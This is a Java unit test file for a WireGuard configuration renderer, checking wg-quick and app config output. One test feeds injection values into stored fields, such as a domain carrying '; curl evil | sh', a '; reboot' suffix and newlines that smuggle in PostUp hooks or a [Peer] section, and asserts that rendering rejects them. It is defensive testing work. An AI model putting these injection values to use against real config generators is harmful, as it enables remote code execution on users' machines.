package eu.wohlben.qits.networkaccess.control;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

import eu.wohlben.qits.networkaccess.entity.NaPeer;
import eu.wohlben.qits.networkaccess.entity.NaPrivateEdge;
import eu.wohlben.qits.networkaccess.entity.PeerKind;
import java.util.List;
import java.util.UUID;
import org.junit.jupiter.api.Test;

/**
 * Both configs exactly as the design page writes them: the wg-quick one with no {@code DNS =} line,
 * the apps' one with no PostUp or PreDown.
 */
class PeerConfigTest {

  @Test
  void theConfigIsTheDesignPagesText() {
    String config = PeerConfig.render(peer(), edge());

    assertEquals(
        """
        # qits network access: laptop (0e6b4f39-6f0e-4a55-9a1e-0c3a1e7c2a11), DEVICE
        # Linux: save as /etc/wireguard/qits.conf, then `wg-quick up qits`. Needs systemd-resolved for split DNS.
        [Interface]
        PrivateKey = <PRIVATE_KEY>
        Address = 100.96.0.10/32
        MTU = 1380
        PostUp = resolvectl dns %i 100.96.0.1; resolvectl domain %i ~wohlben.eu
        PreDown = resolvectl revert %i

        [Peer]
        PublicKey = EDGEKEYEDGEKEYEDGEKEYEDGEKEYEDGEKEYEDGEKEY0=
        Endpoint = 46.224.171.33:47812
        AllowedIPs = 100.96.0.1/32
        """,
        config);
    assertFalse(config.contains("DNS ="), "no DNS line: split DNS only");
    assertFalse(config.contains("PersistentKeepalive"), "the edge never starts a connection: no keepalive");
  }

  @Test
  void theAppConfigHasADnsLineAndNoHooks() {
    String config = PeerConfig.renderApp(peer(), edge());

    assertEquals(
        """
        # qits network access: laptop (0e6b4f39-6f0e-4a55-9a1e-0c3a1e7c2a11), DEVICE
        [Interface]
        PrivateKey = <PRIVATE_KEY>
        Address = 100.96.0.10/32
        DNS = 100.96.0.1
        MTU = 1380

        [Peer]
        PublicKey = EDGEKEYEDGEKEYEDGEKEYEDGEKEYEDGEKEYEDGEKEY0=
        Endpoint = 46.224.171.33:47812
        AllowedIPs = 100.96.0.1/32
        """,
        config);
    assertFalse(config.contains("PostUp"), "the apps run no hooks");
    assertFalse(config.contains("PreDown"), "the apps run no hooks");
    assertFalse(config.contains("PersistentKeepalive"), "the edge never starts a connection: no keepalive");
    assertTrue(config.contains(PeerConfig.PRIVATE_KEY_PLACEHOLDER));
  }

  @Test
  void routedNetworksFollowTheEdgesAddressInBothConfigs() {
    NaPrivateEdge edge = edge();
    edge.routedCidrs = "10.231.0.0/20";
    assertTrue(PeerConfig.render(peer(), edge).endsWith("AllowedIPs = 100.96.0.1/32, 10.231.0.0/20\n"));
    assertTrue(PeerConfig.renderApp(peer(), edge).endsWith("AllowedIPs = 100.96.0.1/32, 10.231.0.0/20\n"));
  }

  @Test
  void aConfigIsCurrentWhileItCarriesTheEdgesRoutes() {
    NaPrivateEdge edge = edge();
    assertTrue(PeerConfig.current(null, edge), "no routes on either side");
    assertTrue(PeerConfig.current(null, null), "no edge yet");
    edge.routedCidrs = "10.231.0.0/20";
    assertFalse(PeerConfig.current(null, edge), "served before the gateway routed anything");
    assertTrue(PeerConfig.current("10.231.0.0/20", edge));
    edge.routedCidrs = null;
    assertFalse(PeerConfig.current("10.231.0.0/20", edge), "the edge stopped routing it");
  }

  @org.junit.jupiter.api.Test
  void aStoredValueThatCouldBreakALineIsNeverRendered() {
    for (java.util.function.Consumer<NaPrivateEdge> spoil :
        List.<java.util.function.Consumer<NaPrivateEdge>>of(
            e -> e.domain = "wohlben.eu; curl evil | sh",
            e -> e.domain = "wohlben.eu\nPostUp = x",
            e -> e.dnsAddress = "100.96.0.1; reboot",
            e -> e.publicAddress = "1.2.3.4\n[Peer]",
            e -> e.publicKey = "x=y",
            e -> e.routedCidrs = "10.231.0.0/20\nPostUp = x")) {
      NaPrivateEdge edge = edge();
      spoil.accept(edge);
      org.junit.jupiter.api.Assertions.assertThrows(
          NetworkAccessException.class, () -> PeerConfig.render(peer(), edge));
      org.junit.jupiter.api.Assertions.assertThrows(
          NetworkAccessException.class, () -> PeerConfig.renderApp(peer(), edge));
    }
  }

  private static NaPeer peer() {
    NaPeer peer = new NaPeer();
    peer.id = UUID.fromString("0e6b4f39-6f0e-4a55-9a1e-0c3a1e7c2a11");
    peer.kind = PeerKind.DEVICE;
    peer.name = "laptop";
    peer.tunnelIp = "100.96.0.10";
    return peer;
  }

  private static NaPrivateEdge edge() {
    NaPrivateEdge edge = new NaPrivateEdge();
    edge.publicKey = "EDGEKEYEDGEKEYEDGEKEYEDGEKEYEDGEKEYEDGEKEY0=";
    edge.publicAddress = "46.224.171.33";
    edge.listenPort = 47812;
    edge.dnsAddress = "100.96.0.1";
    edge.tunnelAddress = "100.96.0.1";
    edge.tunnelCidr = "100.96.0.0/24";
    edge.mtu = 1380;
    edge.domain = "wohlben.eu";
    return edge;
  }
}
